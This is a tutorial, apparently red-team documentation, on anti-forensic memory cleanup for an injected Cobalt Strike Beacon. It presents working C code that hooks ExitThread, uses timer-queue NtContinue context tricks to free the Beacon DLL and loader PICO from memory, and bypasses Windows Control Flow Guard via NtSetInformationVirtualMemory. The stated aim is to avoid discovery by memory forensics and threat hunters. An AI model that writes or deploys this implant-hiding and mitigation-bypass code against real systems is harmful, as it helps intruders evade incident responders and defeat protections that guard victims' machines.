# Memory Cleanup

Beacon has a couple of different commands that allow you to run new sessions, such as `spawn` and `inject`.  These work in two different ways - spawn runs a new process (the current spawnto) and injects Beacon shellcode into it; whereas inject injects shellcode into an existing process.  The end result of both commands are the same - you get a new session - but the way these sessions are torn down (when you issue the `exit` command) differ.

The Beacon injected via the spawn command will call [ExitProcess](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-exitprocess), which will terminate the entire process and all running threads, and releases all allocated memory back to the operating system.  The Beacon injected via the inject command will call [ExitThread](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-exitthread), which only terminates the calling thread (the one being used to run Beacon).  The process itself and all allocated memory remain in place.

This is undesirable because we don't want the Beacon payload, or the tradecraft PICO, to be left hanging around in memory where they could be discovered by memory forensics or threat hunters, etc.  One solution is to leave everything in memory, but in an obfuscated state (e.g. mask everything before calling ExitThread), another is to free the memory from the process.  Freeing sounds better to me, so let's do that.

Since we can hook ExitThread in the PICO, you'd think it would be a relatively easy exercise to call VirtualFree on everything and be done with it, but this isn't the case unfortunately.  The PICO in particular cannot free itself because the calling thread would attempt to return to freed memory and crash.  The workaround is to schedule the call to VirtualFree on a timer, which will get executed from the threadpool.  This provides a safe way for the calling thread to return without crashing.

This _cleanup_memory_ function will take a pointer to our MEMORY_LAYOUT structure to free both the DLL and PICO from memory.

```c
void cleanup_memory ( MEMORY_LAYOUT * memory );
```

cleanup.h

In the implementation, we setup a timer and use it to call [RtlCaptureContext](https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtlcapturecontext) to populate the given `CONTEXT` structure with valid CPU register values from the calling thread.  We then create two duplicates of that context and modify the relevant registers to build calls to VirtualFree - one to free the DLL and one to free the PICO.

Two new timers are then created to call [NtContinue](https://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FNT%20Objects%2FThread%2FNtContinue.html), using these two CONTEXT structures as their first argument.  We put a fairly significant delay (500ms) on these timers so that we have a chance to complete the call to the real ExitThread before the memory is freed.

```c
#include <windows.h>
#include "memory.h"
#include "tcg.h"

DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateTimerQueue      ( );
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$CreateTimerQueueTimer ( PHANDLE, HANDLE, WAITORTIMERCALLBACK, PVOID, DWORD, DWORD, ULONG );
DECLSPEC_IMPORT VOID   WINAPI KERNEL32$ExitThread            ( DWORD );
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetProcessHeap        ( );
DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$HeapAlloc             ( HANDLE, DWORD, SIZE_T );
DECLSPEC_IMPORT VOID   WINAPI KERNEL32$RtlCaptureContext     ( PCONTEXT );
DECLSPEC_IMPORT VOID   WINAPI KERNEL32$Sleep                 ( DWORD );
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$VirtualFree           ( LPVOID, SIZE_T, DWORD );

DECLSPEC_IMPORT ULONG  NTAPI  NTDLL$NtContinue               ( CONTEXT *, BOOLEAN );

#define memcpy(x, y, z) __movsb ( ( unsigned char * ) x, ( unsigned char * ) y, z );

void cleanup_memory ( MEMORY_LAYOUT * memory )
{
    CONTEXT ctx      = { 0 };
    ctx.ContextFlags = CONTEXT_ALL;

    HANDLE timer_queue = KERNEL32$CreateTimerQueue ( ), timer = NULL;

    if ( KERNEL32$CreateTimerQueueTimer ( &timer, timer_queue, ( WAITORTIMERCALLBACK ) ( KERNEL32$RtlCaptureContext ), &ctx, 0, 0, WT_EXECUTEINTIMERTHREAD ) )
    {
        /* give RtlCaptureContext a chance to run */
        KERNEL32$Sleep ( 100 );

        if ( ctx.Rip != 0 )
        {
            HANDLE    heap     = KERNEL32$GetProcessHeap ( );
            CONTEXT * ctx_free = ( CONTEXT * ) KERNEL32$HeapAlloc ( heap, HEAP_ZERO_MEMORY, sizeof ( CONTEXT ) * 2 );

            for ( int i = 0; i < 2; i++ ) {
                memcpy ( &ctx_free [ i ], &ctx, sizeof ( CONTEXT ) );
            }

            /*
             * we use VirtualFree here because
             * the loader uses VirtualAlloc
             */

            /* the dll */
            ctx_free[ 0 ].Rsp -= sizeof ( PVOID );
            ctx_free[ 0 ].Rip = ( DWORD64 ) ( KERNEL32$VirtualFree );
            ctx_free[ 0 ].Rcx = ( DWORD64 ) ( memory->Dll.BaseAddress );
            ctx_free[ 0 ].Rdx = ( DWORD64 ) ( 0 );
            ctx_free[ 0 ].R8  = ( DWORD64 ) ( MEM_RELEASE );

            /* this pico */
            ctx_free[ 1 ].Rsp -= sizeof ( PVOID );
            ctx_free[ 1 ].Rip = ( DWORD64 ) ( KERNEL32$VirtualFree );
            ctx_free[ 1 ].Rcx = ( DWORD64 ) ( memory->Pico.BaseAddress );
            ctx_free[ 1 ].Rdx = ( DWORD64 ) ( 0 );
            ctx_free[ 1 ].R8  = ( DWORD64 ) ( MEM_RELEASE );

            /* give a decent delay so ExitThread has time to be called */
            KERNEL32$CreateTimerQueueTimer ( &timer, timer_queue, ( WAITORTIMERCALLBACK ) ( NTDLL$NtContinue ), &ctx_free [ 0 ], 500, 0, WT_EXECUTEINTIMERTHREAD );
            KERNEL32$CreateTimerQueueTimer ( &timer, timer_queue, ( WAITORTIMERCALLBACK ) ( NTDLL$NtContinue ), &ctx_free [ 1 ], 500, 0, WT_EXECUTEINTIMERTHREAD );
        }
    }
}
```

cleanup.c

To call this from the PICO, we can just do:

```c
#include "cleanup.h"

VOID WINAPI _ExitThread ( DWORD dwExitCode )
{
    /* free memory */
    cleanup_memory ( &g_memory );

    /* call the real exit thread */
    FUNCTION_CALL call = { 0 };

    call.ptr  = ( PVOID ) ( KERNEL32$ExitThread );
    call.argc = 1;

    call.args [ 0 ]  = spoof_arg ( dwExitCode );

    spoof_call ( &call );
}
```

pico.c

Remember to add the hook for ExitThread as well.

```bash
# hook functions in the DLL
addhook "WININET$InternetConnectA"  "_InternetConnectA"
addhook "KERNEL32$ExitThread"       "_ExitThread"
addhook "KERNEL32$Sleep"            "_Sleep"
```

pico.spec

## Control Flow Guard

The above cleanup code will only work "some" of the time depending on what process Beacon is injected into, as some applications are built with a protection called [Control Flow Guard](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard) (CFG).  This is designed to prevent exploitation from memory corruption vulnerabilities by only allowing calls to CFG targets to be made from valid CFG call sites.

In our case, we're pointing execution at VirtualFree by manually setting the `Rip` field of the CONTEXT structure, which will get executed by NtContinue.  VirtualFree is a CFG target, but NtContinue is not a valid CFG call site, which leads to a CFG violation.

The "bypass" for this is actually quite straightforward, as we can just call [NtSetInformationVirtualMemory](https://ntdoc.m417z.com/ntsetinformationvirtualmemory) to make NtContinue a valid call site   ¯\_(ツ)_/¯

We'll have a function to check if the process was built with CFG, and one to "disable" CFG at a given function address.

```c
BOOL cfg_enabled ( );
BOOL bypass_cfg ( PVOID address );
```

cfg.h

```c
#include <windows.h>

#define NT_SUCCESS(status) ( ( NTSTATUS ) ( status ) >= 0 )
#define NtCurrentProcess() ( ( HANDLE ) ( ULONG_PTR ) -1 )

typedef struct {
    ULONG ExtendedProcessInfo;
    ULONG ExtendedProcessInfoBuffer;
} EXTENDED_PROCESS_INFORMATION;

typedef enum {
    ProcessUserModeIOPL = 16,
    ProcessCookie = 36
} PROCESSINFOCLASS;

typedef struct {
    DWORD                 dwNumberOfOffsets;
    PULONG                plOutput;
    PCFG_CALL_TARGET_INFO ptOffsets;
    PVOID                 pMustBeZero;
    PVOID                 pMoarZero;
} VM_INFORMATION;

typedef enum {
    VmPrefetchInformation,
    VmPagePriorityInformation,
    VmCfgCallTargetInformation
} VIRTUAL_MEMORY_INFORMATION_CLASS;

typedef struct {
    PVOID  VirtualAddress;
    SIZE_T NumberOfBytes;
} MEMORY_RANGE_ENTRY;

typedef enum {
    MemoryBasicInformation
} MEMORY_INFORMATION_CLASS;

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess     ( HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG );
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryVirtualMemory          ( HANDLE, PVOID, MEMORY_INFORMATION_CLASS, PVOID, SIZE_T, PSIZE_T );
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtSetInformationVirtualMemory ( HANDLE, VIRTUAL_MEMORY_INFORMATION_CLASS, SIZE_T, MEMORY_RANGE_ENTRY *, PVOID, ULONG );

BOOL cfg_enabled ( )
{
    EXTENDED_PROCESS_INFORMATION proc_info = { 0 };

    NTSTATUS status = 0;

    proc_info.ExtendedProcessInfo       = ProcessControlFlowGuardPolicy;
    proc_info.ExtendedProcessInfoBuffer = 0;

    status = NTDLL$NtQueryInformationProcess ( NtCurrentProcess ( ), ProcessCookie | ProcessUserModeIOPL, &proc_info, sizeof ( proc_info ), NULL );

    if ( ! NT_SUCCESS ( status ) ) {
        return FALSE;
    }

    return proc_info.ExtendedProcessInfoBuffer;
}

BOOL bypass_cfg ( PVOID address )
{
    MEMORY_BASIC_INFORMATION mbi = { 0 };
    VM_INFORMATION           vmi = { 0 };
    MEMORY_RANGE_ENTRY       mre = { 0 };
    CFG_CALL_TARGET_INFO     cti = { 0 };

    NTSTATUS status = NTDLL$NtQueryVirtualMemory ( NtCurrentProcess ( ), address, MemoryBasicInformation, &mbi, sizeof ( mbi ), 0 );

    if ( ! NT_SUCCESS ( status ) ) {
        return FALSE;
    }

    if ( mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE ) {
        return FALSE;
    }

    cti.Offset = ( ULONG_PTR ) address - ( ULONG_PTR ) mbi.BaseAddress;
    cti.Flags  = CFG_CALL_TARGET_VALID;

    mre.NumberOfBytes  = ( SIZE_T ) mbi.RegionSize;
    mre.VirtualAddress = ( PVOID ) mbi.BaseAddress;

    ULONG output = 0;

    vmi.dwNumberOfOffsets = 0x1;
    vmi.plOutput          = &output;
    vmi.ptOffsets         = &cti;
    vmi.pMustBeZero       = 0x0;
    vmi.pMoarZero         = 0x0;

    status = NTDLL$NtSetInformationVirtualMemory ( NtCurrentProcess ( ), VmCfgCallTargetInformation, 1, &mre, ( PVOID ) &vmi, ( ULONG ) sizeof ( vmi ) );

    if ( status == 0xC00000F4 )
    {
        /* the size parameter is not valid. try 24 instead, which is a known size for older windows versions */
        status = NTDLL$NtSetInformationVirtualMemory ( NtCurrentProcess ( ), VmCfgCallTargetInformation, 1, &mre, ( PVOID ) &vmi, 24 );
    }

    if ( ! NT_SUCCESS ( status ) )
    {
        /* STATUS_INVALID_PAGE_PROTECTION - CFG wasn't enabled */
        if ( status == 0xC0000045 )
        {
            /* pretend we bypassed it so timers can continue */
            return TRUE;
        }

        return FALSE;
    }

    return TRUE;
}
```

cfg.c

We can then update the cleanup code in the PICO:

```c
void cleanup_memory ( MEMORY_LAYOUT * memory )
{
    /* is cfg enabled? */
    BOOL enabled = cfg_enabled ( );

    if ( enabled ) {
        /* try to bypass it at NtContinue */
        if ( bypass_cfg ( NTDLL$NtContinue ) ) {
            enabled = FALSE;
        }
    }

    /*
     * just return if we
     * failed to bypass it
     */

    if ( enabled ) {
        return;
    }

    /*
     * crack on and setup a timer
     * to free the memory regions
     */
    ...
}
```

The following diagram shows a before and after of both Beacon and the PICO being freed from memory.

![image](image removed)
